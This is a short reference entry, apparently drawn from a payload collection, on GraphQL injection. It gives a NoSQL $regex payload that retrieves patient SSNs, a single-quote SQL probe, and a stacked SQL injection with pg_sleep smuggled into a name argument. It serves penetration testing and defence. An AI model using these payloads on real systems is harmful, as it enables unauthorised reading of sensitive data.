---
id: patt-graphql-injection-injections
name: GraphQL Injection — Injections
description: Use `$regex` inside a `search` parameter.
tags: [web, payloadsallthethings, graphql, graphql-introspection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:GraphQL Injection/README.md
---

## Injections

> SQL and NoSQL Injections are still possible since GraphQL is just a layer between the client and the database.

### NOSQL Injection

Use `$regex` inside a `search` parameter.

```js
{
  doctors(
    options: "{\"limit\": 1, \"patients.ssn\" :1}", 
    search: "{ \"patients.ssn\": { \"$regex\": \".*\"}, \"lastName\":\"Admin\" }")
    {
      firstName lastName id patients{ssn}
    }
}
```

### SQL Injection

Send a single quote `'` inside a GraphQL parameter to trigger the SQL injection

```js
{ 
    bacon(id: "1'") { 
        id, 
        type, 
        price
    }
}
```

Simple SQL injection inside a GraphQL field.

```powershell
query {
  user(name: "patt';SELECT 1;SELECT pg_sleep(30);--'") {
    id
    email
  }
}
```
